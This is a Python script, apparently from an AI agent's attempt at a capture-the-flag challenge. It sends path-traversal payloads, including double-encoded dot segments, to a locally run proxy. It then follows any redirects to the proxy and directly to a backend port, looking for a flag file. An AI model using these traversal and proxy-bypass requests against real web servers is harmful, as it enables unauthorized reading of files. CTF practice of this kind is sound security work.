#!/usr/bin/env python3
from __future__ import annotations

import os
import re
import socket
import subprocess
import time
from pathlib import Path
from urllib.parse import urlsplit, urlunsplit


ROOT = Path("/work")
SRC = ROOT / "solve" / "attempt-codex-02" / "src"
ATT = ROOT / "solve" / "attempt-codex-03"
OUT = ATT / "redirect_follow_outputs"
LOG = ATT / "redirect_follow_semantics.log"


def recv_all(port: int, target: str, host: str = "edge.local") -> bytes:
    payload = (
        f"GET {target} HTTP/1.1\r\n"
        f"Host: {host}\r\n"
        "Accept: text/html,application/json,*/*\r\n"
        "Connection: close\r\n\r\n"
    ).encode("latin1")
    data = bytearray()
    with socket.create_connection(("127.0.0.1", port), timeout=3) as s:
        s.settimeout(3)
        s.sendall(payload)
        try:
            while True:
                chunk = s.recv(65536)
                if not chunk:
                    break
                data += chunk
        except socket.timeout:
            pass
    return bytes(data)


def first(resp: bytes) -> str:
    return resp.split(b"\r\n", 1)[0].decode("latin1", "replace")


def location(resp: bytes) -> str:
    m = re.search(br"\r\nlocation:\s*([^\r\n]+)", resp, re.I)
    return m.group(1).decode("latin1", "replace") if m else ""


def dot_normalize(path: str) -> str:
    out: list[str] = []
    for part in path.split("/"):
        if part in ("", "."):
            continue
        if part == "..":
            if out:
                out.pop()
        else:
            out.append(part)
    return "/" + "/".join(out)


def main() -> int:
    OUT.mkdir(exist_ok=True)
    proc = subprocess.Popen(["./deploy/run-local.sh"], cwd=SRC, stdout=subprocess.PIPE, stderr=subprocess.STDOUT)
    try:
        time.sleep(2)
        triggers = [
            "/static//..//flag.txt",
            "/static//..//..//flag.txt",
            "/static//..//%2e%2e//flag.txt",
            "/static//..//&//flag.txt",
            "/static//..//&//..//flag.txt",
            "/static//..//%26//..//flag.txt",
            "/static//..//%252e%252e//flag.txt",
        ]
        lines: list[str] = []
        idx = 0
        for trigger in triggers:
            initial = recv_all(8080, trigger)
            loc = location(initial)
            (OUT / f"{idx:03d}_initial.bin").write_bytes(initial)
            lines.append(f"{idx:03d} trigger={trigger!r} initial={first(initial)!r} location={loc!r}")
            idx += 1
            if not loc:
                continue
            parsed = urlsplit(loc)
            candidates = [
                parsed.path or "/",
                dot_normalize(parsed.path or "/"),
                (parsed.path or "/").replace("/static/../", "/"),
                (parsed.path or "/").replace("/static/../../", "/"),
            ]
            # Also test the path plus query if any.
            if parsed.query:
                candidates.append((parsed.path or "/") + "?" + parsed.query)
            for cand in list(dict.fromkeys(candidates)):
                for label, port in [("proxy", 8080), ("direct", 15081)]:
                    try:
                        resp = recv_all(port, cand)
                    except Exception as e:
                        resp = f"ERROR {type(e).__name__}: {e}".encode()
                    (OUT / f"{idx:03d}_{label}.bin").write_bytes(resp)
                    flaggy = any(x in resp for x in [b"R3CTF{", b"r3ctf{", b"FLAG", b"flag"])
                    lines.append(f"{idx:03d} {label} cand={cand!r} first={first(resp)!r} flaggy={flaggy} bytes={len(resp)}")
                idx += 1
        LOG.write_text("\n".join(lines) + "\n")
        print(LOG.read_text())
        return 0
    finally:
        proc.terminate()
        try:
            proc.wait(timeout=3)
        except subprocess.TimeoutExpired:
            proc.kill()


if __name__ == "__main__":
    raise SystemExit(main())
